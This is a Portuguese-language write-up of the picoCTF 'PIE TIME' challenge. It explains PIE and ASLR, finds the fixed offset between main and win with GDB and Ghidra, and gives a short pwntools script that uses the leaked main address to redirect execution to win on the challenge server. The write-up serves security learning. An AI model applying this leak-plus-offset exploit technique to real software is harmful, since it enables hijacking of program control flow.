# Write-up — PIE TIME (picoCTF)

**Categoria:** Binary Exploitation
**Desafio:** PIE TIME
**Plataforma:** picoCTF

## 1. Identificando as proteções

Meu primeiro passo, sabendo que enfrentaria algum tipo de proteção por já ter pesquisado o nome do desafio, foi utilizar o Linux para verificar as proteções presentes no binário.

Para isso, utilizei o `checksec`, que apresentou o seguinte resultado:

```
RELRO           STACK CANARY      NX            PIE
Full RELRO      Canary found      NX enabled    PIE enabled

RPATH      RUNPATH      Symbols       FORTIFY
No RPATH   No RUNPATH   49 Symbols     No

Fortified       Fortifiable     FILE
0               1               vuln(3)
```

O resultado confirmou que o binário possuía PIE habilitado, justamente a proteção mencionada no nome e na descrição do desafio.

## 2. Entendendo o PIE e o ASLR

Antes de continuar, fui pesquisar sobre as duas tecnologias envolvidas para entender como poderia contornar essa proteção.

**PIE (Position Independent Executable)**

O PIE permite que o executável seja carregado em diferentes posições da memória. Dessa forma, o endereço absoluto das funções do programa não precisa ser sempre o mesmo.

Isso dificulta ataques que dependem de endereços fixos, pois uma função que estava em determinado endereço pode estar em outro durante uma execução diferente.

**ASLR (Address Space Layout Randomization)**

O ASLR é um mecanismo de segurança do sistema operacional que randomiza a disposição de regiões da memória durante a execução de um programa.

Isso significa que endereços de regiões como o executável, a stack, o heap e bibliotecas compartilhadas podem mudar entre execuções.

As duas tecnologias trabalham juntas nesse cenário: o PIE permite que o executável seja carregado em posições diferentes, enquanto o ASLR participa da escolha dessas posições aleatórias.

Entretanto, durante minhas pesquisas, encontrei um detalhe importante: embora os endereços absolutos mudem, a distância relativa entre funções do mesmo executável permanece constante.

Em outras palavras, se uma função estiver 162 bytes distante de outra, essa distância continuará sendo a mesma, independentemente da posição em que o executável for carregado.

Foi justamente essa característica que decidi explorar.

## 3. Analisando os endereços das funções

Utilizando o GDB, executei o comando `disas` para observar as funções `main` e `win`, identificando o endereço da primeira instrução de cada uma.

Na função `win`, encontrei:

```
0x00000000000012aa <+0>: endbr64
```

Na função `main`, encontrei:

```
0x000000000000134c
```

Com esses dois endereços em mãos, fiz uma subtração para descobrir a distância entre as funções:

```
main = 0x134c
win  = 0x12aa

0x134c - 0x12aa = 0xa2
```

O resultado foi `0xa2`, equivalente a 162 bytes.

Isso significava que a função `win` estava 162 bytes antes da função `main`.

## 4. Analisando o código no Ghidra

Como terceira etapa da minha análise, utilizei o Ghidra para observar melhor a estrutura do programa e entender seu funcionamento.

Na função `main`, encontrei o seguinte código decompilado:

```c
undefined8 main(void)

{
  long in_FS_OFFSET;
  code *local_20;
  code *local_18;
  long local_10;

  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  signal(0xb,segfault_handler);
  setvbuf(stdout,(char *)0x0,2,0);
  printf("Address of main: %p\n",main);
  printf("Enter the address to jump to, ex => 0x12345: ");
  __isoc99_scanf(&DAT_0010209e,&local_20);
  printf("Your input: %lx\n",(ulong)local_20);
  local_18 = local_20;
  (*local_20)();
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return 0;
}
```

O trecho que mais chamou minha atenção foi:

```c
printf("Address of main: %p\n",main);
```

O próprio programa imprimia o endereço atual da função `main`.

Além disso, observei que o programa recebia um endereço fornecido pelo usuário e tentava executar uma função a partir dele:

```c
local_18 = local_20;
(*local_20)();
```

Ou seja, o programa permitia que eu informasse diretamente o endereço para o qual queria direcionar a execução.

Isso tornava a função `win` o nosso alvo.

## 5. Acessando o servidor do desafio

Com a distância entre as funções já descoberta e sabendo que o próprio programa revelaria o endereço atualizado de `main`, iniciei a conexão com o servidor disponibilizado pela picoCTF.

Ao executar o programa remotamente, ele apresentou o endereço atual da função `main`.

Como eu já sabia que a função `win` estava 162 bytes antes dela, bastava subtrair esse valor do endereço recebido.

Assim, utilizando a distância que havia encontrado anteriormente, cheguei ao seguinte endereço:

```
0x596eafda12aa
```

Esse era o endereço para o qual eu precisava direcionar a execução do programa.

## 6. Automatizando e obtendo a flag

Fazer essa conta na mão a cada conexão não faz sentido, já que o leak muda a cada execução por causa do ASLR. Por isso, automatizei o processo inteiro com o pwntools: conectar, capturar o endereço de `main` que o próprio programa imprime, calcular o endereço de `win` subtraindo a distância fixa de `0xa2` e devolver esse endereço na hora em que o programa pede.

```python
from pwn import *

p = remote(HOST, PORT)  # host e porta fornecidos pela plataforma no momento da conexão

p.recvuntil(b"Address of main: ")
main_leak = int(p.recvline().strip(), 16)  # endereço de main, vazado pelo próprio programa

win_addr = main_leak - 0xa2  # distância fixa entre win e main, descoberta no GDB

p.recvuntil(b"ex => 0x12345: ")
p.sendline(hex(win_addr).encode())  # devolve o endereço calculado de win

print(p.recvall().decode())
```

Como o deslocamento entre `win` e `main` não muda — só a base em que o binário é carregado —, o cálculo feito em cima do leak funciona em qualquer execução, independente de onde o ASLR tenha colocado o programa na memória daquela vez. Rodando o script, o programa desvia a execução para `win`, que abre o `flag.txt` do servidor e imprime a flag na saída.
